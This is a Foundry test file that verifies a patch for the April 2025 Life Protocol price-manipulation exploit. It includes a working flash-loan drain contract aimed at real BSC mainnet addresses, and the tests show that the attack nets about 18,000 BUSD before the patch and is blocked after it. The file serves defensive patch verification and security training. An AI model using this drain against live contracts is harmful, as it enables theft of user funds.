// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Life Protocol (April 2025) pump-and-dump.
//
// The fix (patch/fix.diff): sell() ends with
//     currentPrice = currentPrice.sub(calculatePriceIncrease(requiredUSDT));
// the mirror image of the step handleRatio() adds to currentPrice on every buy. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-04-Lifeprotocol_exp --match-path test/Lifeprotocol_patch.sol -vv

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface ILifeProtocol {
    function buy(uint256 lifeTokenAmount) external;
    function sell(uint256 amount) external;
    function currentPrice() external view returns (uint256);
    function buyBackReserve() external view returns (uint256);
}

address constant LIFE_PROTOCOL = 0x42e2773508e2AE8fF9434BEA599812e28449e2Cd;
address constant DPP = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
address constant BUSD = 0x55d398326f99059fF775485246999027B3197955;
address constant LIFE = 0x19B2834f99Fb9eB4164CB5b49046Ec207F894197;

/// The DeFiHackLabs attack from test/Lifeprotocol_exp.sol (the inline setUp / testExploit /
/// DPPFlashLoanCall), moved into its own contract so it can run against both versions.
/// Same calls and constants as the Playground's synthetic exploit.
contract LifeProtocolDrain {
    uint256 public quoteAmount = 110000 * 1e18;

    function run() external {
        IERC20Like(BUSD).approve(LIFE_PROTOCOL, quoteAmount);
        IERC20Like(LIFE).approve(LIFE_PROTOCOL, quoteAmount);
        IDPP(DPP).flashLoan(0, quoteAmount, address(this), abi.encodePacked(uint256(1)));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount_, bytes calldata) external {
        for (uint256 i = 0; i < 53; i++) {
            ILifeProtocol(LIFE_PROTOCOL).buy(1000 * 1e18);
        }
        for (uint256 i = 0; i < 53; i++) {
            ILifeProtocol(LIFE_PROTOCOL).sell(1000 * 1e18);
        }
        IERC20Like(BUSD).transfer(DPP, quoteAmount_);
    }
}

/// The same 53 buys + 53 sells, paid with the trader's own BUSD instead of a flash loan,
/// so the round trip completes on the patched code and its result can be measured.
contract RoundTripper {
    function run() external {
        IERC20Like(BUSD).approve(LIFE_PROTOCOL, type(uint256).max);
        IERC20Like(LIFE).approve(LIFE_PROTOCOL, type(uint256).max);
        for (uint256 i = 0; i < 53; i++) {
            ILifeProtocol(LIFE_PROTOCOL).buy(1000 * 1e18);
        }
        for (uint256 i = 0; i < 53; i++) {
            ILifeProtocol(LIFE_PROTOCOL).sell(1000 * 1e18);
        }
    }
}

contract LifeprotocolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x42e2773508e2ae8ff9434bea599812e28449e2cd.hex";
    ILifeProtocol constant LP = ILifeProtocol(LIFE_PROTOCOL);
    IERC20Like constant busd = IERC20Like(BUSD);
    IERC20Like constant life = IERC20Like(LIFE);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 48703546 - 1);
        vm.label(LIFE_PROTOCOL, "LifeProtocolContract");
        vm.label(DPP, "DODO DPP");
        vm.label(BUSD, "BUSD");
        vm.label(LIFE, "LIFE");
    }

    function _applyPatch() internal {
        vm.etch(LIFE_PROTOCOL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployDrain() internal returns (LifeProtocolDrain) {
        return new LifeProtocolDrain{salt: bytes32(uint256(0x11fe))}();
    }

    /// Control: on the original code the attack nets ~18,045 BUSD out of the protocol.
    function test_vulnerable_exploitDrainsReserve() public {
        uint256 protocolBefore = busd.balanceOf(LIFE_PROTOCOL);
        LifeProtocolDrain drain = _deployDrain();
        drain.run();
        uint256 profit = busd.balanceOf(address(drain));
        emit log_named_decimal_uint("vulnerable: attacker profit (BUSD)", profit, 18);
        emit log_named_decimal_uint("vulnerable: protocol BUSD lost", protocolBefore - busd.balanceOf(LIFE_PROTOCOL), 18);
        emit log_named_decimal_uint("vulnerable: currentPrice after", LP.currentPrice(), 18);
        assertGt(profit, 18_000e18, "vulnerable contract should be drained");
    }

    /// The patched contract: the same flash-loan attack cannot repay the loan and reverts;
    /// the protocol keeps its BUSD and its price.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 protocolBefore = busd.balanceOf(LIFE_PROTOCOL);
        uint256 priceBefore = LP.currentPrice();
        LifeProtocolDrain drain = _deployDrain();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        drain.run();

        assertEq(busd.balanceOf(address(drain)), 0, "attacker gets nothing");
        assertEq(busd.balanceOf(LIFE_PROTOCOL), protocolBefore, "protocol BUSD untouched");
        assertEq(LP.currentPrice(), priceBefore, "price untouched");
        emit log_named_decimal_uint("patched: protocol BUSD kept", busd.balanceOf(LIFE_PROTOCOL), 18);
    }

    /// The same 53 buys + 53 sells with the trader's own 110,000 BUSD: on the patched code
    /// the sells walk the price back down, so the round trip loses money instead of
    /// draining the reserve.
    function test_patched_roundTripLoses() public {
        _applyPatch();
        uint256 capital = 110_000e18;
        RoundTripper trader = new RoundTripper{salt: bytes32(uint256(0x11ff))}();
        deal(BUSD, address(trader), capital);
        uint256 protocolBefore = busd.balanceOf(LIFE_PROTOCOL);
        uint256 priceBefore = LP.currentPrice();

        trader.run();

        uint256 traderAfter = busd.balanceOf(address(trader));
        emit log_named_decimal_uint("patched: currentPrice before", priceBefore, 18);
        emit log_named_decimal_uint("patched: currentPrice after round trip", LP.currentPrice(), 18);
        emit log_named_decimal_uint("patched: trader BUSD after (from 110,000)", traderAfter, 18);
        emit log_named_decimal_uint("patched: round-trip loss (BUSD)", capital - traderAfter, 18);
        assertLt(traderAfter, capital, "round trip must not profit");
        assertGt(busd.balanceOf(LIFE_PROTOCOL), protocolBefore, "protocol reserve must not shrink");
        assertEq(life.balanceOf(address(trader)), 0, "all LIFE sold back");
    }

    /// Normal use still works: a buy raises the price as before, a sell pays 90% of the
    /// current price immediately and lowers the price by the same rule.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(BUSD, alice, 10_000e18);
        vm.startPrank(alice);
        busd.approve(LIFE_PROTOCOL, type(uint256).max);
        life.approve(LIFE_PROTOCOL, type(uint256).max);

        uint256 p0 = LP.currentPrice();
        LP.buy(1000e18);
        uint256 p1 = LP.currentPrice();
        assertEq(life.balanceOf(alice), 1000e18, "bought 1000 LIFE");
        assertEq(busd.balanceOf(alice), 10_000e18 - p0 * 1000, "paid 1000 x price");
        assertGt(p1, p0, "buy raises the price");

        uint256 busdBefore = busd.balanceOf(alice);
        LP.sell(500e18);
        uint256 paid = (p1 * 90 / 100) * 500e18 / 1e18;
        assertEq(busd.balanceOf(alice) - busdBefore, paid, "sell pays 90% of the current price");
        assertEq(life.balanceOf(alice), 500e18, "500 LIFE left");
        uint256 p2 = LP.currentPrice();
        assertEq(p2, p1 - paid / 100000, "sell lowers the price by the buy-side step");
        assertGt(p2, p0, "a partial sell does not undo the whole buy");
        vm.stopPrank();
        emit log_named_decimal_uint("price before buy", p0, 18);
        emit log_named_decimal_uint("price after buy", p1, 18);
        emit log_named_decimal_uint("price after sell", p2, 18);
    }
}
